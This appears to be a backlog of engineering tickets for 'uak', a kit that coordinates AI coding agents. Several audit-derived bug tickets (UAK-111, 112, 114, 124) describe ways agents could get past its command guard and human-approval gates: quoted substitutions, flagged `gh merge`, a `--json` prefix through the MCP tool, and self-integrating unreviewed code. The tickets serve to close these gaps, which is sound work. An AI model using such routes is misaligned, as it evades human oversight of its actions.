- **Acceptance:** critic.txt about commit A stays valid at commit B when `git diff A B` touches no UI path (the same paths that make `done` ask for shots); a UI change keeps today's refusal, the missing-critic and stale-critic messages name the fallback: any subagent given kit's design-critic prompt file, writing the same critic.txt, the product-ui skill documents the fallback in one paragraph, Why: UpiixSol (12 and 16 Nov 2026) "design-critic is in .claude/agents but the Agent tool of the session does not list it, so done cannot get a SHIP"; private sprint on v6.4.0, "critic.txt is about another commit" ×3 in one night. docs/blackbox/harvest-2026-11.md #7
- **Tests:** critique_valid_after_non_ui_commit, critique_stale_after_ui_commit, messages_name_the_fallback
- **Verify:** `python3 kit/.uak/tests/test_critic_stale_ui_only.py`
- **Next step:** the critic-stale check at kit/.uak/bin/lib/done.sh:56

## UAK-094 · The banner's version comes from VERSION, and the lint and the checklist know it

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** scripts/make_media.py, scripts/kit_lint.py, CONTRIBUTING.md, kit/.uak/tests/test_banner_version.py
- **Acceptance:** make_media.py reads major.minor from kit/.uak/VERSION for the banner's eyebrow and writes it next to the PNG (docs/media/banner.version), kit_lint fails when banner.version differs from VERSION's major.minor, naming the command that regenerates it, the release checklist in CONTRIBUTING.md lists the banner, Why (release v6.4.0, 2026-11-16): the banner still said v6.1 after three releases; the version was a literal and no check read it. docs/blackbox/harvest-2026-11.md #8
- **Tests:** banner_text_uses_version_file, lint_flags_a_stale_banner
- **Verify:** `python3 kit/.uak/tests/test_banner_version.py`
- **Next step:** the eyebrow literal at scripts/make_media.py:103
## UAK-110 · One identity, one live task also holds for heartbeat, log, checkpoint and handoff

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/claim.sh, kit/.uak/bin/lib/tx.sh, kit/.uak/tests/test_one_live_renew.py
- **Acceptance:** an identity whose claim on X expired and that then claimed Y cannot renew X: `heartbeat`, `log`, `checkpoint` and `handoff` on X refuse with UAK_CODE one-live-task and say which task is live and how to give X up (release) or take it back (release Y first), a claim that is not expired, or an identity with no other live claim, renews as today; UAK_MULTI_CLAIM=1 keeps its meaning, a claim file whose Lease-Until is empty or not a number counts as live for the one-live-task check (it cannot be used to take a second task), and `tick` reports it, Why (audit of v6.5.0, docs/audit-2026-11.md #1 and #10; first found by a TLA+ model of claims in a fork: trace claim t1, lease expires, claim t2, heartbeat t1): heartbeat_mutate checks only the owner and refresh_lease rewrites Lease-Until
- **Tests:** expired_claim_cannot_be_renewed_with_another_live, log_and_checkpoint_refuse_too, unexpired_claim_renews, damaged_lease_counts_as_live
- **Verify:** `python3 kit/.uak/tests/test_one_live_renew.py`
- **Next step:** heartbeat_mutate at kit/.uak/bin/lib/claim.sh:250, check_collisions at claim.sh:44, refresh_lease at kit/.uak/bin/lib/tx.sh:117

## UAK-111 · The guard treats a substitution inside quotes as code, sees `gh … merge` with flags, and refuses a plain push to claims

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/guard, kit/.uak/tests/test_guard_substitution.py
- **Acceptance:** a double-quoted span that contains a command substitution (`$(` or a backtick) is not dropped as prose: the rules see its contents, so a blocked command inside a commit message or an echo is blocked, the merge rule matches `gh` with flags between the words (`gh -R o/r pr merge`, `gh pr --repo o/r merge`), a `git push` whose destination is the claims branch (`claims`, `refs/heads/claims`, `HEAD:claims`) is blocked with the reason (claims is written only by uak commands); the engine's own pushes are not affected (they do not pass through the hook), a `git` or `gh` segment that pushes or merges and contains a variable, a substitution or a backslash in the ref answers `ask` (the human decides), not allow, every existing guard test still passes and `guard bash` on `ls` and on a plain commit stays within the process counts of test_v592 (builtins only), Why (audit of v6.5.0, docs/audit-2026-11.md #3, #4, #5): reproduced with `guard check`; the guard is a text filter, so each rule is a speed bump that must at least see what runs
- **Tests:** substitution_in_double_quotes_is_checked, gh_merge_with_flags_is_blocked, push_to_claims_is_blocked, dynamic_ref_asks, plain_commands_stay_on_builtins
- **Verify:** `python3 kit/.uak/tests/test_guard_substitution.py`
- **Next step:** strip_prose and the gh rule (~line 100) in kit/.uak/bin/guard

## UAK-112 · The MCP `uak_cli` tool cannot run a passed command the guard does not see

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/uak-mcp, kit/.uak/tests/test_mcp_runs_commands.py
- **Acceptance:** the refusal of commands that run a passed command looks past a leading `--json` (and any other global flag) to the command name, `red` is in the set (it runs `-- CMD` and `--cmd CMD`), and the set is derived from commands.tsv plus the explicit list, with a test that fails when a new command of that kind is added without it, the refusal names the terminal as the place to run it, as today, Why (audit of v6.5.0, docs/audit-2026-11.md #2): `["--json","loop",…]` and `red ID -- CMD` reached eval without the guard
- **Tests:** json_prefix_does_not_hide_the_command, red_is_refused, registry_and_set_agree
- **Verify:** `python3 kit/.uak/tests/test_mcp_runs_commands.py`
- **Next step:** RUNS_COMMANDS at kit/.uak/bin/uak-mcp:394 and the test at line 401

## UAK-113 · The merge lock's renewer stops when the merge that started it dies

- **Type:** bug
- **Priority:** P1
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/tests/test_merge_renewer_orphan.py
- **Acceptance:** the background loop that renews merge-lock.md exits within one interval after its parent process is gone (kill -9 of the merge), without pushing again, a normal merge still renews and releases the lock as today, Why (audit of v6.5.0, docs/audit-2026-11.md #6): the EXIT trap does not run on SIGKILL (a harness timeout, the OOM killer) and the orphan kept the queue locked
- **Tests:** renewer_exits_after_parent_is_killed, normal_merge_releases_the_lock
- **Verify:** `python3 kit/.uak/tests/test_merge_renewer_orphan.py`
- **Next step:** the renewer subshell at kit/.uak/bin/lib/review-merge.sh:~926

## UAK-114 · An unapproved task cannot be recorded INTEGRATED by its owner

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/done.sh, kit/.uak/tests/test_integrate_unreviewed.py
- **Acceptance:** `integrate` of a CLAIMED, BLOCKED or AVAILABLE task whose content is on main, with no valid approval, needs a human (`UAK_HUMAN=NAME … --reason TEXT`); an agent gets the same refusal as from REVIEW, with the line the human runs, the record of such an integrate says `Integrated-Outside: unreviewed`, and `stats` counts it, with a valid approval of that SHA by another seen identity, an agent integrates as today (UAK-092 behaviour kept), Why (audit of v6.5.0, docs/audit-2026-11.md #7): integrate_mutate required a human only when the task was in REVIEW, so an owner could unlock dependents on unreviewed code
- **Tests:** owner_cannot_integrate_unapproved_claimed_task, human_records_it_as_unreviewed, approved_sha_still_integrates
- **Verify:** `python3 kit/.uak/tests/test_integrate_unreviewed.py`
- **Next step:** integrate_mutate at kit/.uak/bin/lib/done.sh:203-241

## UAK-115 · Temp files get unpredictable names and Python helpers get timeouts

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/wt, kit/.uak/bin/doctor, kit/.uak/bin/bb, kit/.uak/bin/lib/dash.py, kit/.uak/tests/test_temp_and_timeouts.py
- **Acceptance:** `wt` (wt-add), `doctor` (doctor-verify) and `bb export` create their temp files with mktemp (or under the git dir) and remove them on every exit path, every `subprocess.run` of git in dash.py has a timeout (30 s) and a TimeoutExpired ends with a one-line message, not a hang or a traceback, a lint check (in the test) finds no `.$$` temp name under ${TMPDIR:-/tmp} in kit/.uak/bin, Why (audit of v6.5.0, docs/audit-2026-11.md #8, #9): predictable names in a shared temp dir, and `uak dash` hanging on an unreachable remote
- **Tests:** no_pid_named_temp_files, temp_files_removed_on_error, dash_times_out_on_a_dead_remote
- **Verify:** `python3 kit/.uak/tests/test_temp_and_timeouts.py`
- **Next step:** kit/.uak/bin/wt:288, kit/.uak/bin/doctor:206, kit/.uak/bin/bb:161, the `git` helper of kit/.uak/bin/lib/dash.py
## UAK-116 · A ledger of every command: name, outcome and milliseconds

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** UAK-125
- **Paths:** kit/.uak/bin/uak, kit/.uak/bin/bb, kit/.uak/tests/test_command_ledger.py
- **Acceptance:** every `uak` command appends one line when it ends to `<git-common-dir>/uak-ledger.pending`: epoch, command (with the `UAK_CALLER` prefix the calls file already uses), task ID when it has one, exit code, UAK_CODE when set, milliseconds, agent, harness. No extra process on the way (shell builtins; the clock from the cache the engine already has, or `$SECONDS`/`EPOCHREALTIME` where bash has them, falling back to whole seconds on bash 3.2), `bb flush` publishes the pending ledger to claims as `metrics/<day>-<machine>.tsv` in the same transaction as the black box lines, then empties it; a flush that fails keeps the lines; the file per day and machine is capped (oldest lines summarized as counts per command and outcome) so claims does not grow without bound, UAK_BLACKBOX=off writes nothing; the existing `uak-blackbox.calls` file and its readers keep working, the output, exit code and process counts of every command stay as they are (test_claims_perf, test_v592), Why (audit of v6.5.0, docs/audit-2026-11.md §4): calls were names only, per machine, with no durations and no outcomes; "how often does `claim` fail and how long does `status` take" could not be answered
- **Tests:** a_command_appends_one_ledger_line, a_failed_command_records_its_code, flush_publishes_and_empties, blackbox_off_writes_nothing, output_and_exit_code_unchanged
- **Verify:** `python3 kit/.uak/tests/test_command_ledger.py`
- **Next step:** the calls counter at kit/.uak/bin/uak:~103 and the flush in kit/.uak/bin/bb

## UAK-117 · `uak metrics`: every speed number next to an instability number

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-116
- **Paths:** kit/.uak/bin/metrics, kit/.uak/bin/lib/commands.tsv, kit/.uak/docs/CLI.md, kit/.uak/tests/test_metrics.py
- **Acceptance:** `uak metrics [--since DAYS] [--task ID] [--json]` reads claims only (ledger files, tasks, reviews, queue, events, black box) and prints, in this order: tasks integrated per day next to tasks reopened, followed up or recorded `Unreviewed`; median hours from claim to INTEGRATED next to the share of tasks rejected at least once and the review rounds per task; per command: calls, error rate, median and p95 milliseconds; human interventions by reason (the queue reasons, `allow`, human integrates); work outside the kit (commits on the base branch without a task, integrates outside the gate, `manual` notes when UAK-121 lands: the section says "not recorded yet" until then), every count is printed with its denominator ("7 of 89"), never a bare percentage for fewer than 20 events, `--task ID` prints one task: time in each state, rounds of review with each verdict and reviewer, who integrated it, its commands and errors, `--json` prints the same numbers as one object with stable keys (documented in CLI.md); commands.tsv gets the row and `gen_registry --check` passes, Why (audit §4; the human, 2026-11-20: "que todo sea medible y cuantificable para poder mejorar el kit"): `stats` counts events but pairs no speed with its cost, and has no per-command error rate or duration
- **Tests:** throughput_is_printed_with_instability, per_command_error_rate_and_p95, small_samples_print_counts, task_view_lists_review_rounds, json_has_stable_keys
- **Verify:** `python3 kit/.uak/tests/test_metrics.py`
- **Next step:** kit/.uak/bin/stats (the reader of claims to copy) and the commands.tsv row

## UAK-118 · Every task records who touched it and which model and harness each one ran

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/uak-coordination, kit/.uak/bin/hook, kit/.uak/bin/lib/tx.sh, kit/.uak/tests/test_task_participants.py
- **Acceptance:** the session record a task already gets (`meta/task-sessions/<ID>/agent-<name>/session-*.md`) also holds `Harness:` and `Model:`, and so does the event line of every mutation (claim, done, review, merge, integrate, handover). The model comes from `UAK_MODEL` when set, else from what the harness hook saw at session start (Claude Code's payload, Codex's), else `unknown`; a subagent's model is its own, not its parent's, a task record lists its participants by role: author(s), reviewers with their verdicts, who merged or integrated, humans who stepped in, `uak status --task ID` prints the participants line; STATE.md keeps its format (test_snapshot stays byte-identical), Why (the human, 2026-11-21: "debemos guardar qué agentes y modelos participaron en una tarea"): the session record had Agent, Session and Started only, and nothing said which model reviewed or wrote a task
- **Tests:** session_record_has_harness_and_model, events_carry_the_model, participants_by_role, unknown_when_nothing_tells, snapshot_unchanged
- **Verify:** `python3 kit/.uak/tests/test_task_participants.py`
- **Next step:** the session files written at kit/.uak/bin/uak-coordination:~381-394 and the harness detection at kit/.uak/bin/hook:~424

## UAK-119 · REVIEW says what it is waiting for, and for how long

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-118
- **Paths:** kit/.uak/bin/lib/status.sh, kit/.uak/bin/lib/dash.py, kit/.uak/bin/lib/dash.html, kit/.uak/tests/test_review_substates.py
- **Acceptance:** a task in REVIEW has one derived sub-state, computed from claims (no new stored state): `waiting for a reviewer`, `in review by NAME`, `changes requested (round N)` after a reject with no newer tip, `re-review (round N)` after the author pushed again, `approved, waiting for CI` when pr-sync knows the checks, `approved, waiting for a human merge` with the queue reason, `approved, waiting for the owner to merge`, `uak status`, `uak status --task ID` and `uak board` print the sub-state and the time spent in it; the dashboard's REVIEW column groups its cards by sub-state, each card with a badge (rounds, rejects) and the time in the sub-state, and a card that sat more than the review lease is marked, the text of the sub-state is the same everywhere (one function); STATE.md keeps its format, Why (the human, 2026-11-21: "a veces está en In review por horas y visualmente no sabes si hubo un rejected, está en CI o lo que sea"; v6.6: UAK-111 and UAK-114 each went through a reject and several rounds and the board showed REVIEW)
- **Tests:** substate_after_a_reject, substate_after_a_new_tip, approved_waiting_for_a_human_names_the_reason, time_in_substate, dashboard_data_groups_by_substate
- **Verify:** `python3 kit/.uak/tests/test_review_substates.py`
- **Next step:** the REVIEW rows in kit/.uak/bin/lib/status.sh and `build()` in kit/.uak/bin/lib/dash.py:~133

## UAK-120 · A task's whole story: `uak timeline ID`, and a click on its card

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-117, UAK-119
- **Paths:** kit/.uak/bin/timeline, kit/.uak/bin/lib/commands.tsv, kit/.uak/docs/CLI.md, kit/.uak/bin/lib/dash.py, kit/.uak/bin/lib/dash.html, kit/.uak/tests/test_task_timeline.py
- **Acceptance:** `uak timeline ID [--json]` prints every move of a task in order, from claims and its history: planned and amended (by whom), claimed, each checkpoint, red recorded, done (PR, evidence), each review (reviewer, model, verdict, the reason of a reject, the SHA), each new tip after a reject with the files it changed, CI results when pr-sync has them, the merge or the human queue with its reason, integrate (and `Unreviewed`), handovers, expired leases and takeovers; each line with its time, the gap since the previous one, the agent, its model and harness, the totals at the end: hours in each state and sub-state, review rounds, agents and models that took part, commands and errors (from the ledger), tokens when published, the dashboard: clicking a card opens the task's story as a vertical timeline with the same lines, colored by kind of move, rejects and human steps standing out, with the sub-state durations as a bar on top; it works from file:// like the rest of the page (data embedded, no server), and Escape or a click outside closes it, a task with no history yet says so; a task from before the model was recorded shows `unknown`, not a guess, Why (the human, 2026-11-21: "presionar sobre una tarea debe mostrar todo el mapa de agentes y movimientos de la tarea súper bien explicado para realmente poder auditar")
- **Tests:** timeline_orders_every_move, a_reject_shows_reason_and_the_next_tip, totals_match_the_lines, json_has_stable_keys, dashboard_embeds_the_timeline
- **Verify:** `python3 kit/.uak/tests/test_task_timeline.py`
- **Next step:** the worklog and event readers in kit/.uak/bin/lib/dash.py (`snapshot`, `build`) and the card markup in kit/.uak/bin/lib/dash.html

## UAK-121 · "I had to do this by hand": manual steps are recorded and counted

- **Type:** feature
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-116, UAK-118
- **Paths:** kit/.uak/bin/bb, kit/.uak/bin/hook, kit/.uak/tests/test_manual_notes.py
- **Acceptance:** `uak bb note manual "what I did by hand" --fix "what the kit should do"` records a note of kind `manual` (next to friction, bug, idea, need), with the task and the command that was missing when given, the output hook recognizes the manual moves the black boxes show most: `git worktree add` in a kit repo, a commit on the base branch from the main checkout (the pre-commit log already has them), `gh pr merge` run by a human after MERGE_HUMAN, a `git push` of claims refused by the guard. Each becomes one `manual` line (auto), at most one per kind per session, AGENTS.md is not touched: the rule that asks for the note is one line in the text `uak bb` prints after a refused or failed command that has a known manual workaround, Why (the human, 2026-11-20: "en qué se tuvo que hacer algo que no estaba en el kit"; harvest 2026-11: "had to git worktree add by hand"): work outside the kit was visible only as "Direct to main: 130 of 222" with no reason
- **Tests:** manual_note_is_recorded_with_task, worktree_add_by_hand_is_noticed_once, human_merge_after_merge_human_is_counted
- **Verify:** `python3 kit/.uak/tests/test_manual_notes.py`
- **Next step:** the note kinds in kit/.uak/bin/bb and the output hook in kit/.uak/bin/hook:~657

## UAK-122 · Tokens per task and per step, also when the session started somewhere else

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/tokens, kit/.uak/tests/test_tokens_elsewhere.py
- **Acceptance:** a transcript whose session started outside the repo counts for the project when its tool calls ran in the main checkout or in a worktree under `<repo>-wt/` (the cwd of the calls, not only the cwd of the session); its subagent transcripts are attributed to the task whose worktree they worked in, tokens are split per step of a task: author work, review, merge gate and lead/coordination, from the worktree and the commands the transcript ran (`uak review`, `uak merge`); `uak tokens --by step` prints it and `--publish` includes it, `Token-Budget: N` in PROJECT.md (per task): `uak next` and `uak status --task` warn when a task's published tokens cross it; no budget, no warning, the transcripts' content is never copied: only counts, model names and task IDs leave the machine (as today), Why (audit §1, 2026-11-20): `uak tokens` answered "no transcripts of this project found" in the kit's own repo, because every session that drives it starts in the home directory; so the cost per task of the kit's own development was unknown
- **Tests:** a_session_started_elsewhere_counts, subagent_tokens_go_to_their_task, tokens_by_step, budget_warns_once_crossed, no_content_leaves_the_machine
- **Verify:** `python3 kit/.uak/tests/test_tokens_elsewhere.py`
- **Next step:** the "a transcript belongs to this project" rule at the top of kit/.uak/bin/tokens

## UAK-123 · `uak autopsy`: the report of an event, written from claims

- **Type:** feature
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** UAK-120
- **Paths:** kit/.uak/bin/autopsy, kit/.uak/bin/lib/commands.tsv, kit/.uak/docs/CLI.md, kit/.uak/tests/test_autopsy.py
- **Acceptance:** `uak autopsy [--since DATE] [--until DATE] [--out FILE] [--claims DIR]` writes one markdown file in the shape of docs/blackbox/*.md: the facts table (kit version, mode, harnesses and models, machines, tasks by final state, commits on the base outside tasks, black box lines, tokens), the `uak metrics` numbers, the ten most repeated errors with their counts, every agent note verbatim marked as untrusted data, the slowest and the most-reviewed tasks with their timelines in short form, and a last section "Findings" left with one line per repeated issue for a human or an agent to complete, it reads claims only (or `--claims DIR`, an extracted checkout, for another repo's event) and runs nothing from it, names of people and repos stay as they are in claims for the team's own report; `--anonymous` replaces agent and human names with roles and drops repo names (for a public autopsy), Why (the human, 2026-11-20: "cuando hagamos la autopsia sea más fácil identificar qué pasó"): each autopsy in docs/blackbox/ was assembled by hand from five commands
- **Tests:** autopsy_has_the_facts_table, top_errors_are_counted, notes_are_marked_untrusted, anonymous_hides_names, reads_an_extracted_claims_dir
- **Verify:** `python3 kit/.uak/tests/test_autopsy.py`
- **Next step:** kit/.uak/bin/stats and scripts/blackbox_harvest.py (what they already count)

## UAK-124 · A pre-push hook that reads the real ref, and the guard reads Mode like the engine

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.githooks/pre-push, kit/.uak/bin/guard, install.sh, kit/.uak/tests/test_pre_push.py
- **Acceptance:** `kit/.githooks/pre-push` reads the refs git is about to push (its stdin) and refuses a push by an agent to the base branch or to the claims branch from outside the engine, with the same reasons as the guard; the engine's own pushes (merge gate, transactions) pass (they set a marker the hook checks), and a human passes with the documented override (`UAK_DIRECT_MAIN=1`, as pre-commit), the installer puts it next to pre-commit under the same rules (another hook manager keeps its hooks; the kit says how to add the check), `guard` reads `Mode` trimmed and case-insensitively, like UAK-114's reader, Why (v6.6 review of UAK-111): the guard reads text, so a ref built by an arbitrary command, or a script written to a file and then run, is not seen; git itself knows the real ref at push time. And `Mode: Marathon` was not marathon for the guard
- **Tests:** push_to_base_is_refused_for_an_agent, push_to_claims_is_refused, engine_pushes_pass, human_override_passes, guard_reads_mode_case_insensitively
- **Verify:** `python3 kit/.uak/tests/test_pre_push.py`
- **Next step:** kit/.githooks/pre-commit (the pattern to copy) and where install.sh places it (~line 285)

## UAK-125 · `uak plan FILE --check`: a plan is validated before a human publishes it

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/plan.sh, kit/.uak/bin/uak, kit/.uak/tests/test_plan_check.py
- **Acceptance:** `uak plan FILE --check` (and `uak plan FILE --amend --check`) runs every validation the publish runs (required fields, ID format and duplicates against main's TASKS.md and the claims backlog, Depends on pointing at existing tasks, Paths overlaps with live claims and with tasks of the same file, OWNERS, a Verify that parses, the amend rules such as a task in REVIEW) and writes nothing: no commit, no push, no message to owners, it needs no UAK_HUMAN: any agent or human may run it; without `--check` the command needs a human as today, it reports every problem of the file in one run, one line per problem naming the task and the field, in the words the publish uses, and exits 0 with `OK plan --check | N tasks would be published` when there is none; the publish itself keeps stopping at its first error (its messages are an API), the output says what it cannot promise: the board can change between the check and the publish, the usage line in commands.tsv is not changed by this task (`--check` is listed in the help text plan.sh prints for a wrong usage); if the registry check needs the flag in commands.tsv, say so in the report instead of widening the scope, Why (2026-11-20 and 21): the v6.5 plan failed at publish on a missing `Depends on` and the human ran the command twice; an amend of UAK-083 was refused for a task in REVIEW; the v6.6 and v6.7 plans were handed to the human unvalidated, because the only way to validate a plan was to publish it, and publishing is the one step reserved to the human
- **Tests:** check_writes_nothing, check_needs_no_human, check_reports_every_problem, check_passes_a_valid_plan, amend_check_names_a_task_in_review
- **Verify:** `python3 kit/.uak/tests/test_plan_check.py`
- **Next step:** plan_mutate in kit/.uak/bin/lib/plan.sh (split the validation from the write) and the UAK_HUMAN requirement for `plan` at kit/.uak/bin/uak:177

## UAK-126 · pre-push lets an agent create the base branch on a remote that does not have it yet (uak demo failed for agents) (follow-up of UAK-124)

- **Type:** follow-up
- **Priority:** P1
- **Depends on:** UAK-124
- **Follow-up of:** UAK-124
- **Paths:** kit/.githooks/pre-push, kit/.uak/bin/guard, install.sh, kit/.uak/tests/test_pre_push.py
- **Freeze-Allowed:** no
- **Acceptance:**
  - pre-push lets an agent create the base branch on a remote that does not have it yet (uak demo failed for agents)
- **Verify:** `python3 kit/.uak/tests/test_pre_push.py`
## UAK-127 · An install without the kit's own tests, with skills on demand

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** install.sh, kit/.uak/bin/doctor, kit/.uak/bin/smoke, kit/.uak/bin/uak-coordination, kit/.uak/bin/lib/commands.tsv, kit/.uak/docs/CLI.md, scripts/kit_hashes.py, kit/.uak/tests/test_install_light.py
- **Acceptance:** `install.sh` no longer copies `kit/.uak/tests/` into a project (112 files, 1.5 MB): a project's `smoke` runs its own checks and the product smoke, and says in one line that the kit's protocol suite runs in the kit's repository. `--with-tests` installs them as today; `--update` removes the kit's test files it recognizes by hash (`known-files.txt`) and keeps any file a team edited or added, the skill library (`.uak/skills/`, 114 files) is not copied whole: the install places only the skills the mode, stack and `--skills` ask for, as today under `.claude/skills` and `.agents/skills`, and `uak skill add NAME` copies one more from the kit's checkout or, with no checkout, from the pinned release (git only, hash-checked like the external skills), a marathon install for Claude Code is under 200 files (was 535, 9.3 MB); the test prints the count and the bytes and fails over the bound, `doctor` does not ask for the test directory, and every command that reads `.uak/tests` or `.uak/skills` works when they are absent, Why (audit of v6.5.0, docs/audit-2026-11.md §1): an install put 535 files and 9.3 MB in a project, of which 108 were the kit's own tests and 114 the skill library; heavy in files, not in context
- **Tests:** install_has_no_kit_tests, with_tests_installs_them, update_removes_only_known_test_files, skill_add_copies_one, marathon_install_under_200_files
- **Verify:** `python3 kit/.uak/tests/test_install_light.py`
- **Next step:** the copy loop at install.sh:107 (`for part in bin docs modes templates tests settings stacks skills`) and the skill placement at install.sh:162-173

## UAK-128 · Windows CI in shards, and one run per commit

- **Type:** feature
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** .github/workflows/test.yml, scripts/kit_lint.py, kit/.uak/tests/test_ci_shards.py
- **Acceptance:** the Windows job runs the test files in shards balanced by each file's measured seconds, as Linux and macOS already do (`kit_lint.py --ci-shards N`), instead of one job per test file; the number of shards is the smallest that keeps the longest shard under 25 minutes with the measured times, and the test computes it from the same table, a push to a branch that has an open pull request does not run the suite twice: the workflow runs on `pull_request` and on pushes to `main` and tags only, a commit on main starts at most 24 jobs (was 121), and a new test file still runs on the three systems with no edit to the workflow, a shard that fails names the test file that failed in its job summary, Why (audit §1): 105 jobs per push and about 200 checks per PR, one job per test file on Windows, on push and again on pull_request; the largest cost in compute, and "every run green" meant reading 121 results
- **Tests:** windows_matrix_is_shards, shards_cover_every_test_file_once, longest_shard_under_the_bound, workflow_runs_once_per_commit
- **Verify:** `python3 kit/.uak/tests/test_ci_shards.py`
- **Next step:** the `windows:` job at .github/workflows/test.yml:67 and `--ci-shards` in scripts/kit_lint.py

## UAK-129 · The reviewer runs Verify and the tests the diff touches; the whole suite runs once, at the merge gate

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/smoke, kit/.uak/bin/lib/tests.sh, kit/.claude/agents/uak-reviewer.md, kit/.uak/modes/sprint.md, kit/.uak/modes/marathon.md, kit/.uak/docs/CLI.md, kit/.uak/tests/test_smoke_affected.py
- **Acceptance:** `smoke --affected [BASE]` runs the lint, the secret scan, the task's Verify and only the test files the diff against BASE touches or names (a test file changed; a test file whose name or imports match a changed engine file; every file when the diff touches `lib/core.sh`, `lib/tx.sh` or the test helpers). It prints which files it chose and why, and how many it left for the gate, the reviewer's instructions and both mode files say: Verify plus `smoke --affected`, and the note of an approval says which was run; the author does the same before `done`, the merge gate keeps running the whole suite on the merged result; nothing an agent sets (an environment variable, a flag) makes the gate run fewer tests, on the kit's own repository the three runs per task become one whole run and two partial ones; the test measures a partial run on a one-file diff under a quarter of the files, Why (audit §1): the suite took 8–10 min and ran three times per task (author, reviewer, gate), the largest cost in time; 152 review rounds in 105 tasks each paid a whole run
- **Tests:** affected_runs_changed_test_files, engine_change_selects_its_tests, core_change_runs_everything, gate_ignores_the_shortcut, prints_what_it_left
- **Verify:** `python3 kit/.uak/tests/test_smoke_affected.py`
- **Next step:** the `UAK_SMOKE_TESTS` selection at kit/.uak/bin/smoke:41-56 and step 26 of kit/.claude/agents/uak-reviewer.md

## UAK-130 · `status` and `next` read one cached fetch of claims

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/cache.sh, kit/.uak/bin/lib/status.sh, kit/.uak/bin/lib/net.sh, kit/.uak/bin/uak-coordination, kit/.uak/tests/test_read_cache.py, kit/.uak/tests/test_claims_perf.py
- **Acceptance:** a read command (`status`, `next`, `inbox`, `board`, `timeline`, `metrics`) reuses the last fetch of claims when it is younger than `Read-Cache: N` seconds of PROJECT.md (default 20; 0 turns it off), and says so in its last line ("claims as of 12 s ago"); `--fresh` fetches now, every command that writes (claim, done, review, merge, heartbeat and the rest) fetches as today and refreshes the cache with what it pushed, so an agent always reads its own writes, two reads within the window cost one fetch: the test counts the fetches, and the second `status` takes under half the time of the first on the fixture, the process targets `test_claims_perf` keeps as expected failures are measured again and lowered to what this reaches; `heartbeat` is not a read and stays out of this task, Why (audit §1; `uak metrics`, 2026-11-21): `status` took 3.7 s and `next` 2.3 s, each a fetch of claims, and agents poll 2.7 times per `done`; the ledger measured `status` at a median of 1.9 s over 13 calls
- **Tests:** second_read_reuses_the_fetch, a_write_refreshes_the_cache, fresh_fetches_now, zero_turns_it_off, read_says_how_old
- **Verify:** `python3 kit/.uak/tests/test_read_cache.py`
- **Next step:** the tip-keyed cache in kit/.uak/bin/lib/cache.sh and the fetch in kit/.uak/bin/lib/net.sh

## UAK-131 · `Merge-Engine: ci`: an approved engine change with every check green does not wait for a human

- **Type:** feature
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/review-merge.sh, kit/.uak/bin/lib/config.sh, kit/.uak/bin/lib/github.sh, kit/.uak/bin/doctor, kit/.uak/docs/WHY.md, kit/.uak/docs/CLI.md, kit/.uak/tests/test_merge_engine_policy.py
- **Acceptance:** `Merge-Engine: human` (the default, today's behavior) or `ci` in `.uak/PROJECT.md`, changed only by a human commit on the base. With `ci`, a task whose diff touches a shared path of the engine list (`.uak/bin/uak`, `.uak/bin/lib/`, `.uak/bin/smoke`, `.githooks/`, CI workflows) merges through the gate when: an identity other than the author approved the exact tip, every check of that SHA on the forge finished green (all runs, not the first), the gate's own smoke passed on the merged result, and the task is in sprint mode or `Review-Independence` is satisfied, lock files, migrations, `PROJECT.md` and the smoke provenance file still go to the human with either value; a check still running or not found is "wait", never green, the task record says `Merge-Policy: ci` and names the checks counted; `uak metrics` counts these merges apart from the human-landed ones, `doctor` warns when `Merge-Engine: ci` is set and the base branch has no required checks on the forge, Why (`uak metrics`, 2026-11-21): the gate sent 39 of 39 queued tasks to a human, 38 of them as "Shared resource/CI needs a human"; 46 of 104 integrated tasks were built by the gate and then landed by a person who added no check of their own
- **Tests:** human_is_the_default, ci_merges_when_every_check_is_green, a_running_check_waits, a_red_check_refuses, lock_files_still_need_a_human, record_names_the_policy
- **Verify:** `python3 kit/.uak/tests/test_merge_engine_policy.py`
- **Next step:** the `shared` list and `RM_REASON="Shared resource/CI needs a human"` at kit/.uak/bin/lib/review-merge.sh:628-655

## UAK-132 · `Merge-Commit` names the task's own merge

- **Type:** bug
- **Priority:** P1
- **Estimate:** 2 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/done.sh, kit/.uak/bin/lib/metrics.py, kit/.uak/tests/test_merge_commit_field.py
